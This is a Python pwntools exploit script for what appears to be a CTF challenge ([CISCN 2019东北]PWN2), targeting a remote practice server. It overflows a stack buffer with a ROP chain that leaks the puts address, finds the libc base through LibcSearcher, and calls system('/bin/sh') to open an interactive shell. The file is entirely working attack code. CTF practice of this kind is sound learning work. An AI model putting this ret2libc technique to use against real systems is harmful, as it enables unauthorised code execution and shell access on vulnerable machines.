from pwn import *
from LibcSearcher import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node5.anna.nssctf.cn', '21489')

elf = ELF('E:\ctf\pwn\[CISCN 2019东北]PWN2\[CISCN 2019东北]PWN2')

# v4 = 0x4 + 8
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
gets_plt = elf.plt['gets']
gets_plt = elf.plt['gets']
pop_rdi = 0x400c83
ret_ = 0x4006b9
s_ = 0x50 + 8
main_ = 0x400B28
encryp_ = 0x4009A0

# 选1
p.sendline(b'1')

payload = flat(b'a' * s_, p64(pop_rdi), p64(puts_got), p64(puts_plt) + p64(encryp_))

p.sendline(payload)
puts_libc = u64(p.recvuntil("\x7f")[-6:].ljust(8, b'\x00'))
print(hex(puts_libc))

libc = LibcSearcher('puts', puts_libc) # libc6_2.27-3ubuntu1_amd64.so
base_addr = puts_libc - libc.dump('puts')
system_addr = base_addr + libc.dump('system')
bin_sh_addr = base_addr + libc.dump('str_bin_sh')

# p.sendline(b'1')
payload = flat(b'a' * s_, p64(ret_), p64(pop_rdi), p64(bin_sh_addr), p64(system_addr))

p.sendline(payload)
p.interactive()